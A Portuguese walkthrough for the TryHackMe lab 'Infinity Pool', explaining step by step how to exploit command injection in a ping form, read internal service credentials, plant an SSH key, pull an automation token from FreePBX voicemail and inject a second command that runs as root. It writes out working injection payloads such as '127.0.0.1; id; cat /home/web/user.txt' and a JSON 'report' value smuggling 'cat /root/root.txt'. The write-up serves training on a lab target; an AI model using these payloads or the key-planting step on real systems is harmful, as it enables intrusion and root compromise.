# Dia 11 - Infinity Pool

Guia da sala [Infinity Pool](https://tryhackme.com/room/hh-infinitypool-5b3548af). A página pública permite injeção de comando; serviços internos revelam credenciais de telefonia e um token de automação, usado numa segunda injeção que executa como `root`.

## 1. Explorar o teste de conectividade

Inicie apenas a Lab Machine e use a Kali conectada à VPN. A porta 80 oferece `/status`, com um formulário que envia `host` a `/internal/netcheck`:

```bash
export TARGET=10.x.x.x
nmap -Pn -sV -p 22,80 "$TARGET"
curl -s "http://$TARGET/status"
curl -s --data-urlencode 'host=127.0.0.1; id; cat /home/web/user.txt' \
  "http://$TARGET/internal/netcheck" | sed -e 's/<[^>]*>//g'
```

O ponto e vírgula faz o servidor executar comandos depois do `ping`, sob a conta `web`. A primeira flag aparece em `/home/web/user.txt`.

## 2. Identificar os serviços internos

O mesmo canal de comandos alcança serviços que escutam apenas no loopback do alvo. Consulte as portas e os endpoints abaixo:

```bash
curl -s --data-urlencode \
  'host=127.0.0.1; ss -ltn; curl -s http://127.0.0.1:3000/api/config; curl -s http://127.0.0.1:9000/health' \
  "http://$TARGET/internal/netcheck" | sed -e 's/<[^>]*>//g'
```

O serviço da porta 3000 mostra o endereço do FreePBX UCP (porta 8080) e credenciais de teste ainda válidas. O serviço da porta 9000 roda como `root` e aceita `POST /jobs/export` com `Authorization: Bearer <automation key>`.

Para navegar no UCP, crie uma chave SSH temporária na Kali e acrescente a chave pública à conta `web` por meio do parâmetro `host` vulnerável. Depois, abra um túnel SSH `-L 8080:127.0.0.1:8080` e acesse `http://127.0.0.1:8080/ucp` no navegador local. Entre com as credenciais lidas em `/api/config`; no painel UCP, adicione o widget **Voicemail**. A mensagem da caixa vinculada ao usuário contém `Automation Key ...` no Caller ID. Anote o token da sua instância. O login do UCP usa JavaScript, então um POST simples do formulário pode falhar mesmo com credenciais corretas.

## 3. Executar a automação como root

Com o token da caixa postal, envie uma solicitação à porta 9000 a partir do próprio alvo, usando o canal de comando do primeiro passo ou o shell SSH. O campo JSON `report` é inserido em um comando `tar` sem escape; `;` permite executar outro comando. Exemplo do pedido interno:

```bash
curl -s -X POST 'http://127.0.0.1:9000/jobs/export' \
  -H "Authorization: Bearer $AUTOMATION_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"report":"x; id; cat /root/root.txt #"}'
```

Se usar o primeiro canal Web, passe esse `curl` inteiro como parte do valor de `host`, com as aspas devidamente protegidas. No teste, a resposta de `/jobs/export` mostrou `uid=0(root)` e a flag de `/root/root.txt`. Envie a segunda resposta, confirme 100%, remova a chave SSH temporária que acrescentou (caso tenha usado esse caminho) e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{n0_...}` |
| 1 | 2 | What is the root flag? | `THM{tr4...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
